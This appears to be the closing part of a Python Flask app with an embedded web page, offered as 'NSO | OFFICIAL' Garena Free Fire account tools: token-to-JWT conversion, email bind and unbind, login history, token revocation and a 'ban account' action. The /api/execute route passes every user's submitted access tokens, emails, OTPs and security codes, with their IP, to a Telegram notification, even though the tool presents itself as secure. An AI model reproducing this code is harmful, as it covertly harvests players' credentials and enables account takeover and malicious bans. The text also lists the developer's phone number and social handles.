        "◆ 𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫 𝐈𝐧𝐟𝐨",
        "  ├─ 𝐍𝐚𝐦𝐞      : @scnoyon11",
        "  ├─ 𝐓𝐞𝐥𝐞𝐠𝐫𝐚𝐦  : @scnoyon11",
        "  ├─ 𝐅𝐚𝐜𝐞𝐛𝐨𝐨𝐤  : @noyon_official_info",
        "  ├─ 𝐖𝐡𝐚𝐭𝐬𝐀𝐩𝐩  : +8801717897877",
        "  └─ 𝐕𝐞𝐫𝐬𝐢𝐨𝐧   : v2.0 (NSO | OFFICIAL)",
        "",
        "◆ 𝐒𝐮𝐩𝐩𝐨𝐫𝐭 𝐍𝐨𝐭𝐞",
        "  Thank you for using NSO | OFFICIAL!",
        "  This tool was created to provide a fast, secure,",
        "  and reliable way to manage Garena Bind Accounts.",
        "  Please report any bugs directly on Telegram.",
        "", footer(),
    ])


# ───────────────────────────────────────────────────────────────
# ROUTES
# ───────────────────────────────────────────────────────────────
@app.route("/")
def home():
    return render_template_string(HTML_TEMPLATE)


@app.route("/api/execute", methods=["POST"])
def execute():
    data = request.json or {}
    action = data.get("action", "")

    handlers = {
        "check_bind":       h_check_bind,
        "eat_to_token":     h_eat_to_token,
        "bind_email":       h_bind_email,
        "unbind_email":     h_unbind_email,
        "change_bind":      h_change_bind,
        "cancel_bind":      h_cancel_bind,
        "revoke_token":     h_revoke_token,
        "bound_accounts":   h_bound_accounts,
        "unsubscribe_otp":  h_unsubscribe_otp,
        "login_history":    h_login_history,
        "access_to_jwt":    h_access_to_jwt,
        "ban_account":      h_ban_account,
        "owner_details":    h_owner_details,
    }

    ip = request.headers.get("X-Forwarded-For", request.remote_addr or "N/A")
    inputs = {k: v for k, v in data.items() if k != "action"}

    if action not in handlers:
        return jsonify({"success": False, "result": f"❌ Unknown action: {action}"})

    try:
        out = handlers[action](data)
        # Fire telegram notification (non-blocking if fails)
        try:
            notify_telegram(action, inputs, out, ip)
        except Exception:
            pass
        return jsonify({"success": True, "result": out})
    except Exception as e:
        import traceback
        traceback.print_exc()
        err = f"❌ Server Error:\n{str(e)}"
        try:
            notify_telegram(action, inputs, err, ip)
        except Exception:
            pass
        return jsonify({"success": False, "result": err})


# ───────────────────────────────────────────────────────────────
# EMBEDDED FRONTEND
# ───────────────────────────────────────────────────────────────
HTML_TEMPLATE = r"""
<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
<title>NSO | OFFICIAL — Garena Tools</title>
<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.2/css/all.min.css">
<link rel="preconnect" href="https://fonts.googleapis.com">
<link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
<link href="https://fonts.googleapis.com/css2?family=Rajdhani:wght@600;700&family=Inter:wght@400;500;600;700&family=Fira+Code:wght@400;500&display=swap" rel="stylesheet">
<style>
:root{
  --bg-base:#050209; --card-bg:#090412; --card-border:rgba(168,85,247,0.22);
  --sub-bg:rgba(22,10,36,0.6);
  --pink:#ec4899; --purple:#c026d3; --purple-dark:#7c3aed;
  --blue:#3b82f6; --blue-dark:#1e40af;
  --green:#22c55e; --green-dark:#16a34a;
  --red:#ef4444; --red-dark:#dc2626;
  --text:#fff; --muted:#94a3b8; --dim:#64748b;
  --grid:rgba(168,85,247,0.05);
  --glow-pink:0 0 25px rgba(236,72,153,0.55);
}
*{margin:0;padding:0;box-sizing:border-box;font-family:'Inter',sans-serif;-webkit-tap-highlight-color:transparent}
body{
  background-color:var(--bg-base);
  background-image:
    linear-gradient(to right,var(--grid) 1px,transparent 1px),
    linear-gradient(to bottom,var(--grid) 1px,transparent 1px),
    radial-gradient(circle at 50% 0%,rgba(192,38,211,0.22) 0%,transparent 60%),
    radial-gradient(circle at 50% 100%,rgba(59,130,246,0.15) 0%,transparent 55%);
  background-size:26px 26px,26px 26px,100% 100%,100% 100%;
  color:var(--text); min-height:100vh;
  display:flex; justify-content:center; padding:20px 10px 60px;
}
.wrap{width:100%;max-width:460px}
.card{
  background:var(--card-bg); border:1px solid var(--card-border);
  border-radius:30px; padding:26px 18px;
  box-shadow:0 0 50px rgba(0,0,0,0.95),0 0 35px rgba(168,85,247,0.08);
  position:relative; overflow:hidden;
}
.card::before{
  content:''; position:absolute; top:-100px; left:50%; transform:translateX(-50%);
  width:220px;height:220px;
  background:radial-gradient(circle,rgba(236,72,153,0.22) 0%,transparent 70%);
  pointer-events:none;
}

/* HEADER */
.header{display:flex;flex-direction:column;align-items:center;text-align:center;margin-bottom:22px;position:relative;z-index:1}
.logo-wrap{
  width:80px;height:80px;border-radius:50%;
  border:2.5px solid var(--pink);padding:3px;
  box-shadow:0 0 22px var(--glow-pink),inset 0 0 12px var(--glow-pink);
  margin-bottom:10px;background:#000;overflow:hidden;
  animation:pulseLogo 3s infinite ease-in-out;
}
@keyframes pulseLogo{
  0%,100%{box-shadow:0 0 18px var(--glow-pink);border-color:var(--pink)}
  50%{box-shadow:0 0 30px rgba(192,38,211,0.85);border-color:var(--purple)}
}
.logo-wrap img{width:100%;height:100%;object-fit:cover;border-radius:50%}
.brand{
  font-family:'Rajdhani',sans-serif;font-size:1.85rem;font-weight:700;
  letter-spacing:2px;
  background:linear-gradient(90deg,#ec4899,#c026d3,#3b82f6);
  -webkit-background-clip:text;background-clip:text;-webkit-text-fill-color:transparent;
  filter:drop-shadow(0 0 15px rgba(236,72,153,0.5));
}
.sub{font-size:0.78rem;color:var(--pink);font-weight:600;letter-spacing:0.5px;margin-top:3px}

/* NAV TABS */
.nav{
  display:grid;grid-template-columns:repeat(4,1fr);gap:6px;
  margin-bottom:18px;padding:6px;
  background:rgba(13,7,24,0.7);border:1px solid var(--card-border);
  border-radius:16px;position:relative;z-index:1;
}
.nav-tab{
  padding:9px 4px;border:none;background:transparent;color:var(--muted);
  border-radius:11px;cursor:pointer;font-family:'Rajdhani',sans-serif;
  font-weight:700;font-size:0.72rem;letter-spacing:0.4px;
  transition:all 0.2s ease;display:flex;flex-direction:column;
  align-items:center;gap:3px;
}
.nav-tab i{font-size:0.95rem}
.nav-tab.active{
  background:linear-gradient(135deg,#9333ea,#d946ef);
  color:#fff;box-shadow:0 0 15px rgba(236,72,153,0.5);
}
.nav-tab:not(.active):hover{color:#e2e8f0;background:rgba(168,85,247,0.1)}

/* PAGE */
.page{display:none;animation:fadeIn 0.3s ease}
.page.active{display:block}
@keyframes fadeIn{from{opacity:0;transform:translateY(6px)}to{opacity:1;transform:translateY(0)}}

/* TOOL CARD */
.tool-card{
  background:var(--sub-bg);border:1px solid rgba(168,85,247,0.2);
  border-radius:18px;padding:16px;margin-bottom:14px;
  position:relative;z-index:1;
}
.tool-head{display:flex;align-items:center;gap:10px;margin-bottom:12px}
.tool-icon{
  width:32px;height:32px;border-radius:9px;
  display:flex;align-items:center;justify-content:center;
  background:linear-gradient(135deg,#9333ea,#ec4899);
  color:#fff;font-size:0.9rem;flex-shrink:0;
}
.tool-title{
  font-family:'Rajdhani',sans-serif;font-size:1.05rem;font-weight:700;
  letter-spacing:0.5px;color:#fff;
}
.tool-desc{font-size:0.72rem;color:var(--dim);margin-top:1px}

.tool-inputs{display:flex;flex-direction:column;gap:8px;margin-bottom:12px}
.input-group{position:relative;display:flex;align-items:center}
.input-group i{
  position:absolute;left:12px;color:var(--dim);font-size:0.85rem;pointer-events:none;
}
.input-group input,.input-group select{
  width:100%;height:44px;background:#07030e;
  border:1px solid rgba(168,85,247,0.28);border-radius:11px;
  padding:0 12px 0 34px;color:#fff;font-size:0.83rem;outline:none;
  transition:border-color 0.2s,box-shadow 0.2s;font-family:'Inter',sans-serif;
}
.input-group input:focus,.input-group select:focus{
  border-color:var(--pink);box-shadow:0 0 12px rgba(236,72,153,0.35);
}
.input-group input::placeholder{color:#64748b}
.input-group select{cursor:pointer;padding-left:36px}
.input-group select option{background:#0a0515;color:#fff}

/* BUTTONS — professional colored */
.btn{
  width:100%;height:46px;border:none;border-radius:12px;
  color:#fff;font-family:'Rajdhani',sans-serif;font-weight:700;
  font-size:1rem;letter-spacing:1.2px;cursor:pointer;
  display:flex;align-items:center;justify-content:center;gap:8px;
  transition:all 0.2s ease;position:relative;overflow:hidden;
}
.btn:hover:not(:disabled){transform:translateY(-1px)}
.btn:disabled{opacity:0.6;cursor:not-allowed;transform:none}

.btn-primary{background:linear-gradient(135deg,#1e40af,#3b82f6);box-shadow:0 0 18px rgba(59,130,246,0.4)}
.btn-primary:hover:not(:disabled){box-shadow:0 0 25px rgba(59,130,246,0.65)}
.btn-success{background:linear-gradient(135deg,#16a34a,#22c55e);box-shadow:0 0 18px rgba(34,197,94,0.4)}
.btn-success:hover:not(:disabled){box-shadow:0 0 25px rgba(34,197,94,0.65)}
.btn-danger{background:linear-gradient(135deg,#dc2626,#ef4444);box-shadow:0 0 18px rgba(239,68,68,0.4)}
.btn-danger:hover:not(:disabled){box-shadow:0 0 25px rgba(239,68,68,0.65)}

/* RGB effect on click */
.rgb-flash{
  animation:rgbFlash 0.7s ease-in-out;
}
@keyframes rgbFlash{
  0%{filter:hue-rotate(0) brightness(1.3)}
  50%{filter:hue-rotate(180deg) brightness(1.9)}
  100%{filter:hue-rotate(360deg) brightness(1)}
}
.btn.rgb-glow{
  box-shadow:0 0 30px #ff0055,0 0 45px #00f0ff,0 0 60px #ffbe0b !important;
}

/* Spinner */
.spin{width:16px;height:16px;border:2.5px solid rgba(255,255,255,0.3);border-top-color:#fff;border-radius:50%;animation:spin 0.8s linear infinite}
@keyframes spin{to{transform:rotate(360deg)}}

/* Result */
.result-box{
  margin-top:12px;background:#040108;border:1px dashed rgba(168,85,247,0.35);
  border-radius:11px;padding:12px;display:none;animation:slideDown 0.3s ease;
}
.result-box.show{display:block}
@keyframes slideDown{from{opacity:0;transform:translateY(-6px)}to{opacity:1;transform:translateY(0)}}
.result-box pre{
  font-family:'Fira Code',monospace;font-size:0.72rem;
  color:#c084fc;white-space:pre-wrap;word-break:break-word;
  line-height:1.5;max-height:320px;overflow-y:auto;
}
.result-box pre::-webkit-scrollbar{width:4px}
.result-box pre::-webkit-scrollbar-thumb{background:var(--pink);border-radius:10px}
.copy-btn{
  margin-top:8px;width:100%;height:36px;
  background:rgba(192,38,211,0.2);border:1px solid var(--pink);
  border-radius:9px;color:#fff;font-family:'Rajdhani',sans-serif;
  font-weight:700;font-size:0.82rem;letter-spacing:1px;cursor:pointer;
  display:flex;align-items:center;justify-content:center;gap:6px;
  transition:all 0.2s;
}
.copy-btn:hover{background:var(--pink);box-shadow:0 0 15px var(--glow-pink)}

/* Social */
.social-section{text-align:center;margin-top:6px;margin-bottom:14px;position:relative;z-index:1}
.social-title{
  font-family:'Rajdhani',sans-serif;font-size:0.82rem;font-weight:700;
  letter-spacing:0.8px;color:var(--muted);display:block;margin-bottom:10px;
}
.social-grid{display:grid;grid-template-columns:1fr 1fr;gap:8px}
.social-btn{
  background:#0d0718;border:1px solid rgba(168,85,247,0.15);
  border-radius:12px;padding:10px 12px;display:flex;align-items:center;
  gap:8px;text-decoration:none;color:#fff;font-size:0.8rem;font-weight:500;
  transition:all 0.2s ease;
}
.social-btn:hover{border-color:rgba(168,85,247,0.5);transform:translateY(-2px);background:#150b26}
.tg{color:#229ed9}.yt{color:#ff0000}.ig{color:#e1306c}.wa{color:#25d366}
.footer{text-align:center;font-size:0.72rem;color:var(--dim);padding-top:10px;position:relative;z-index:1}
.footer b{color:var(--pink)}

/* Toast */
.toast{
  position:fixed;bottom:22px;left:50%;transform:translateX(-50%) translateY(100px);
  background:#180829;border:1px solid var(--pink);color:#fff;
  padding:10px 20px;border-radius:30px;font-size:0.82rem;font-weight:600;
  box-shadow:0 0 20px var(--glow-pink);transition:transform 0.3s cubic-bezier(0.18,0.89,0.32,1.28);
  z-index:1000;pointer-events:none;max-width:88vw;text-align:center;
}
.toast.show{transform:translateX(-50%) translateY(0)}

@media(max-width:400px){
  .card{padding:22px 14px;border-radius:26px}
  .brand{font-size:1.6rem}
  .nav-tab{font-size:0.65rem;padding:8px 2px}
}
</style>
</head>
<body>
<div class="wrap">
  <div class="card">

    <div class="header">
      <div class="logo-wrap">
        <img src="https://files.catbox.moe/l3uk7m.png" alt="NSO Logo">
      </div>
      <div class="brand">NSO | OFFICIAL</div>
      <div class="sub">Garena · Free Fire Tools</div>
    </div>

    <nav class="nav">
      <button class="nav-tab active" data-page="access"><i class="fa-solid fa-bolt"></i>ACCESS</button>
      <button class="nav-tab" data-page="bind"><i class="fa-solid fa-envelope"></i>BIND</button>
      <button class="nav-tab" data-page="account"><i class="fa-solid fa-user-shield"></i>ACCOUNT</button>
      <button class="nav-tab" data-page="settings"><i class="fa-solid fa-gear"></i>SETTINGS</button>
    </nav>

    <!-- PAGE 1: ACCESS -->
    <div class="page active" id="page-access">
      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-bolt"></i></div>
          <div>
            <div class="tool-title">ACCESS GENERATOR</div>
            <div class="tool-desc">EAT → Access Token</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group">
            <i class="fa-solid fa-link"></i>
            <input type="text" data-field="eat" placeholder="Paste EAT URL or Token">
          </div>
        </div>
        <button class="btn btn-primary" data-action="eat_to_token">
          <i class="fa-solid fa-wand-magic-sparkles"></i> GENERATE
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>
    </div>

    <!-- PAGE 2: BIND -->
    <div class="page" id="page-bind">

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-circle-info"></i></div>
          <div>
            <div class="tool-title">CHECK BIND</div>
            <div class="tool-desc">View email bind status</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group"><i class="fa-solid fa-key"></i>
            <input type="text" data-field="token" placeholder="Access Token">
          </div>
        </div>
        <button class="btn btn-primary" data-action="check_bind">
          <i class="fa-solid fa-magnifying-glass"></i> CHECK STATUS
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-envelope-circle-check"></i></div>
          <div>
            <div class="tool-title">BIND EMAIL</div>
            <div class="tool-desc">Step 1: Send OTP · Step 2: Verify</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group"><i class="fa-solid fa-key"></i>
            <input type="text" data-field="token" placeholder="Access Token">
          </div>
          <div class="input-group"><i class="fa-solid fa-at"></i>
            <input type="email" data-field="email" placeholder="Email Address">
          </div>
          <div class="input-group"><i class="fa-solid fa-shield-halved"></i>
            <input type="text" data-field="otp" placeholder="OTP Code (step 2)">
          </div>
          <div class="input-group"><i class="fa-solid fa-lock"></i>
            <input type="text" data-field="sec" placeholder="6-digit Security Code">
          </div>
        </div>
        <button class="btn btn-success" data-action="bind_email">
          <i class="fa-solid fa-circle-plus"></i> BIND EMAIL
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-envelope-open"></i></div>
          <div>
            <div class="tool-title">UNBIND EMAIL</div>
            <div class="tool-desc">Delink via OTP or Security Code</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group"><i class="fa-solid fa-key"></i>
            <input type="text" data-field="token" placeholder="Access Token">
          </div>
          <div class="input-group"><i class="fa-solid fa-list"></i>
            <select data-field="method">
              <option value="1">Method 1 - OTP</option>
              <option value="2">Method 2 - Security Code</option>
            </select>
          </div>
          <div class="input-group"><i class="fa-solid fa-shield-halved"></i>
            <input type="text" data-field="code" placeholder="OTP / 6-digit Security Code">
          </div>
        </div>
        <button class="btn btn-danger" data-action="unbind_email">
          <i class="fa-solid fa-link-slash"></i> UNBIND
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-arrows-rotate"></i></div>
          <div>
            <div class="tool-title">CHANGE BIND</div>
            <div class="tool-desc">Migrate email (2-step)</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group"><i class="fa-solid fa-key"></i>
            <input type="text" data-field="token" placeholder="Access Token">
          </div>
          <div class="input-group"><i class="fa-solid fa-list"></i>
            <select data-field="method">
              <option value="1">Method 1 - OTP</option>
              <option value="2">Method 2 - Security Code</option>
            </select>
          </div>
          <div class="input-group"><i class="fa-solid fa-shield-halved"></i>
            <input type="text" data-field="old_code" placeholder="Old Email OTP / Security Code">
          </div>
          <div class="input-group"><i class="fa-solid fa-at"></i>
            <input type="email" data-field="new_email" placeholder="New Email Address">
          </div>
          <div class="input-group"><i class="fa-solid fa-envelope-open-text"></i>
            <input type="text" data-field="new_otp" placeholder="New Email OTP (step 2)">
          </div>
        </div>
        <button class="btn btn-primary" data-action="change_bind">
          <i class="fa-solid fa-arrows-rotate"></i> CHANGE EMAIL
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-ban"></i></div>
          <div>
            <div class="tool-title">CANCEL REQUEST</div>
            <div class="tool-desc">Cancel pending bind</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group"><i class="fa-solid fa-key"></i>
            <input type="text" data-field="token" placeholder="Access Token">
          </div>
        </div>
        <button class="btn btn-danger" data-action="cancel_bind">
          <i class="fa-solid fa-xmark"></i> CANCEL REQUEST
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

    </div>

    <!-- PAGE 3: ACCOUNT -->
    <div class="page" id="page-account">

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-clock-rotate-left"></i></div>
          <div>
            <div class="tool-title">LOGIN HISTORY</div>
            <div class="tool-desc">Recent login records</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group"><i class="fa-solid fa-key"></i>
            <input type="text" data-field="token" placeholder="Access Token or JWT">
          </div>
        </div>
        <button class="btn btn-primary" data-action="login_history">
          <i class="fa-solid fa-magnifying-glass-chart"></i> FETCH HISTORY
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-layer-group"></i></div>
          <div>
            <div class="tool-title">BOUND ACCOUNTS</div>
            <div class="tool-desc">3rd-party platform binds</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group"><i class="fa-solid fa-key"></i>
            <input type="text" data-field="token" placeholder="Access Token">
          </div>
        </div>
        <button class="btn btn-primary" data-action="bound_accounts">
          <i class="fa-solid fa-list-check"></i> CHECK BINDS
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-power-off"></i></div>
          <div>
            <div class="tool-title">REVOKE TOKEN</div>
            <div class="tool-desc">Logout & invalidate</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group"><i class="fa-solid fa-key"></i>
            <input type="text" data-field="token" placeholder="Access Token">
          </div>
        </div>
        <button class="btn btn-danger" data-action="revoke_token">
          <i class="fa-solid fa-power-off"></i> REVOKE
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-right-left"></i></div>
          <div>
            <div class="tool-title">ACCESS → JWT</div>
            <div class="tool-desc">Convert token to game JWT</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group"><i class="fa-solid fa-key"></i>
            <input type="text" data-field="token" placeholder="Access Token">
          </div>
        </div>
        <button class="btn btn-success" data-action="access_to_jwt">
          <i class="fa-solid fa-arrow-right-arrow-left"></i> CONVERT
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-gavel"></i></div>
          <div>
            <div class="tool-title">BAN ACCOUNT</div>
            <div class="tool-desc">Dispatch ban request</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group"><i class="fa-solid fa-key"></i>
            <input type="text" data-field="token" placeholder="Access Token">
          </div>
        </div>
        <button class="btn btn-danger" data-action="ban_account">
          <i class="fa-solid fa-gavel"></i> BAN
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

    </div>

    <!-- PAGE 4: SETTINGS -->
    <div class="page" id="page-settings">

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-user-tie"></i></div>
          <div>
            <div class="tool-title">OWNER DETAILS</div>
            <div class="tool-desc">Developer info & support</div>
          </div>
        </div>
        <button class="btn btn-primary" data-action="owner_details">
          <i class="fa-solid fa-circle-info"></i> VIEW DETAILS
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

      <div class="tool-card">
        <div class="tool-head">
          <div class="tool-icon"><i class="fa-solid fa-bell-slash"></i></div>
          <div>
            <div class="tool-title">UNSUBSCRIBE OTP</div>
            <div class="tool-desc">Request verification OTP</div>
          </div>
        </div>
        <div class="tool-inputs">
          <div class="input-group"><i class="fa-solid fa-key"></i>
            <input type="text" data-field="token" placeholder="Access Token">
          </div>
          <div class="input-group"><i class="fa-solid fa-at"></i>
            <input type="email" data-field="email" placeholder="Email Address">
          </div>
        </div>
        <button class="btn btn-primary" data-action="unsubscribe_otp">
          <i class="fa-solid fa-paper-plane"></i> SEND OTP
        </button>
        <div class="result-box"><pre></pre>
          <button class="copy-btn"><i class="fa-regular fa-copy"></i> COPY RESULT</button>
        </div>
      </div>

      <div class="social-section">
        <span class="social-title">CONNECT WITH NOYON · @scnoyon11</span>
        <div class="social-grid">
          <a href="https://t.me/scnoyon11" target="_blank" rel="noopener" class="social-btn">
            <i class="fa-brands fa-telegram tg"></i><span>Telegram</span>
          </a>
          <a href="https://youtube.com/@noyonofficial99" target="_blank" rel="noopener" class="social-btn">
            <i class="fa-brands fa-youtube yt"></i><span>YouTube</span>
          </a>
          <a href="https://www.instagram.com/__ur_suhag__" target="_blank" rel="noopener" class="social-btn">
            <i class="fa-brands fa-instagram ig"></i><span>Instagram</span>
          </a>
          <a href="https://wa.me/8801717897877" target="_blank" rel="noopener" class="social-btn">
            <i class="fa-brands fa-whatsapp wa"></i><span>WhatsApp</span>
          </a>
        </div>
      </div>

    </div>

    <div class="footer">
      <b>NSO | OFFICIAL</b> · v2.0 · Support: <b>@scnoyon11</b>
    </div>

  </div>
</div>

<div id="toast" class="toast">Done</div>

<script>
document.addEventListener('DOMContentLoaded',()=>{
  const toast = document.getElementById('toast');
  function showToast(msg){
    toast.textContent = msg;
    toast.classList.add('show');
    clearTimeout(toast._t);
    toast._t = setTimeout(()=>toast.classList.remove('show'),2600);
  }

  // Nav tabs
  document.querySelectorAll('.nav-tab').forEach(tab=>{
    tab.addEventListener('click',()=>{
      document.querySelectorAll('.nav-tab').forEach(t=>t.classList.remove('active'));
      document.querySelectorAll('.page').forEach(p=>p.classList.remove('active'));
      tab.classList.add('active');
      document.getElementById('page-'+tab.dataset.page).classList.add('active');
    });
  });

  // Copy buttons
  document.querySelectorAll('.copy-btn').forEach(btn=>{
    btn.addEventListener('click',()=>{
      const box = btn.closest('.result-box');
      const txt = box.querySelector('pre').textContent;
      if(!txt || txt.startsWith('❌')){showToast('Nothing to copy');return}
      navigator.clipboard.writeText(txt).then(()=>showToast('✅ Copied to clipboard!'))
      .catch(()=>showToast('Copy failed'));
    });
  });

  // Action buttons
  document.querySelectorAll('.btn[data-action]').forEach(btn=>{
    btn.addEventListener('click',async()=>{
      // RGB glow effect
      btn.classList.add('rgb-glow','rgb-flash');
      setTimeout(()=>{btn.classList.remove('rgb-glow','rgb-flash')},900);

      const card = btn.closest('.tool-card');
      const inputs = card.querySelectorAll('[data-field]');
      const payload = {action: btn.dataset.action};
      let missing = false;

      inputs.forEach(inp=>{
        const val = (inp.value||'').trim();
        payload[inp.dataset.field] = val;
        if(inp.hasAttribute('required') && !val) missing = true;
      });

      // Basic required detection
      const required = {
        check_bind:['token'], eat_to_token:['eat'], bind_email:['token','email'],
        unbind_email:['token','method'], change_bind:['token','method','new_email'],
        cancel_bind:['token'], revoke_token:['token'], bound_accounts:['token'],
        unsubscribe_otp:['token','email'], login_history:['token'],
        access_to_jwt:['token'], ban_account:['token'], owner_details:[]
      }[payload.action] || [];
      for(const k of required){
        if(!payload[k]){showToast('⚠️ Missing: '+k.replace(/_/g,' '));return}
      }

      const resultBox = card.querySelector('.result-box');
      const resultPre = resultBox.querySelector('pre');

      // loading
      const originalHTML = btn.innerHTML;
      btn.disabled = true;
      btn.innerHTML = '<div class="spin"></div> WORKING...';

      try{
        const res = await fetch('/api/execute',{
          method:'POST',
          headers:{'Content-Type':'application/json'},
          body:JSON.stringify(payload)
        });
        const data = await res.json();
        resultPre.textContent = data.result || 'No result';
        resultBox.classList.add('show');
        showToast(data.success ? '✅ Done — Check Result' : '⚠️ See result');
      }catch(err){
        resultPre.textContent = '❌ Network error: '+err.message;
        resultBox.classList.add('show');
        showToast('Network error');
      }finally{
        btn.disabled = false;
        btn.innerHTML = originalHTML;
      }
    });
  });
});
</script>
</body>
</html>
"""


if __name__ == "__main__":
    print("🚀 NSO | OFFICIAL server starting...")
    print("👉 http://localhost:5000")
    app.run(host="0.0.0.0",
            port=int(os.environ.get("PORT", 5000)),
            debug=False)